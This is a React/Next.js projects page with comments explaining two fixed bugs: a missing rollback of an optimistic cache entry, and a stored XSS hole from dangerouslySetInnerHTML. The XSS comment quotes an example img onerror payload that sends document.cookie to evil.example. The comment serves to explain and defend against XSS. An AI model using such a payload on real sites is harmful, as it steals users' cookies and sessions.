'use client';
import { useQuery, useQueryClient } from '@tanstack/react-query';
import { useForm } from 'react-hook-form';
import { zodResolver } from '@hookform/resolvers/zod';
import { z } from 'zod';
import { Card } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { api } from '@/services/api';
import type { Project } from '@/types';

const schema = z.object({
  name: z.string().min(2),
  key: z.string().regex(/^[A-Za-z][A-Za-z0-9]{1,9}$/),
  description: z.string().optional(),
});
type FormValues = z.infer<typeof schema>;

export default function ProjectsPage() {
  const client = useQueryClient();
  const { data = [] } = useQuery({
    queryKey: ['projects'],
    queryFn: () => api<Project[]>('/projects'),
  });
  const form = useForm<FormValues>({ resolver: zodResolver(schema) });

  const create = async (values: FormValues) => {
    const optimisticProject = {
      _id: crypto.randomUUID(),
      ...values,
      description: values.description ?? '',
      updatedAt: new Date().toISOString(),
    };
    client.setQueryData<Project[]>(['projects'], (projects = []) => [
      optimisticProject,
      ...projects,
    ]);
    try {
      await api('/projects', { method: 'POST', body: JSON.stringify(values) });
      form.reset();
      await client.invalidateQueries({ queryKey: ['projects'] });
    } catch {
      // BUG (fixed below): failed create never rolled back the optimistic entry.
      // Original code:
      //   } catch {
      //     form.setError('root', { message: 'Unable to create project' });
      //   }
      //
      // Why it's a problem: create() adds a fake "optimisticProject" (with a
      // random crypto.randomUUID() as _id) straight into the React Query cache
      // before the API call even finishes. If the POST /projects call then
      // fails (network error, validation error, server down), the code only
      // showed a form error — it never removed that fake project from the
      // cache. So the UI kept showing a project that was never actually
      // created on the backend. It would silently disappear on the next page
      // refresh/refetch, which is confusing: the user believes the project
      // was created, works with it, then it's gone.
      //
      // Fix: on failure, filter the optimistic entry back out of the cache
      // (by its fake _id) in addition to showing the form error, so the UI
      // never displays data that doesn't exist on the server.
      client.setQueryData<Project[]>(['projects'], (projects = []) =>
        projects.filter((project) => project._id !== optimisticProject._id),
      );
      form.setError('root', { message: 'Unable to create project' });
    }
  };

  return (
    <div className="space-y-8">
      <div>
        <p className="text-sm font-medium text-primary">Plan the work</p>
        <h1 className="mt-1 text-3xl font-semibold">Projects</h1>
      </div>
      <Card className="p-5">
        <h2 className="mb-4 font-semibold">Create project</h2>
        <form className="grid gap-3 md:grid-cols-4" onSubmit={form.handleSubmit(create)}>
          <Input placeholder="Project name" {...form.register('name')} />
          <Input placeholder="Key (e.g. WEB)" {...form.register('key')} />
          <Input placeholder="Description (optional)" {...form.register('description')} />
          <Button>Create project</Button>
          {form.formState.errors.root && (
            <p className="text-sm text-red-600">{form.formState.errors.root.message}</p>
          )}
        </form>
      </Card>
      <div className="grid gap-4 md:grid-cols-2">
        {data.map((project) => (
          <Card key={project._id} className="p-5">
            <div className="flex items-center gap-3">
              <span className="rounded-md bg-primary/10 px-2 py-1 text-xs font-bold text-primary">
                {project.key}
              </span>
              <h2 className="font-semibold">{project.name}</h2>
            </div>
            {/*
              BUG (fixed below): this rendered project.description as raw HTML,
              which is a stored XSS vulnerability.
              Original code:
                <p
                  className="mt-3 text-sm text-slate-500"
                  dangerouslySetInnerHTML={{ __html: project.description || 'No description yet.' }}
                />

              Why it's a problem: project.description is user-supplied text
              (typed into the "Create project" form above) with no sanitization
              anywhere on the way in or out. dangerouslySetInnerHTML tells React
              to inject this string directly into the DOM as real HTML instead
              of escaping it as text. Any user could put something like
              <img src=x onerror="fetch('https://evil.example/steal?c='+document.cookie)">
              in a project description, and it would execute in the browser of
              every single user who views that project card - a stored XSS
              attack that could steal auth tokens/cookies or take actions as
              that user.

              Fix: descriptions are plain text, not HTML, so render them as
              normal JSX text content. React escapes text content automatically,
              so this alone removes the vulnerability - no dangerouslySetInnerHTML
              needed at all.
            */}
            <p className="mt-3 text-sm text-slate-500">
              {project.description || 'No description yet.'}
            </p>
          </Card>
        ))}
      </div>
    </div>
  );
}

// NOTE - separate gap, not fixed in this file:
// There is no link/button anywhere on this page taking a user from a project
// card into a project detail view (e.g. `/projects/[projectId]`), and no such
// route folder exists under apps/web/app/(dashboard)/projects/. The dashboard
// page links to `/projects/${project._id}`, but that route doesn't exist, so
// clicking a project from the dashboard 404s. The backend already supports
// per-project task listing/creation (`GET/POST /projects/:projectId/tasks`),
// but there is currently no frontend page that calls it. This needs a new
// `apps/web/app/(dashboard)/projects/[projectId]/page.tsx` file (task list +
// "add task" form) - it's a missing feature, not a one-line fix, so it's
// called out here rather than silently fixed.
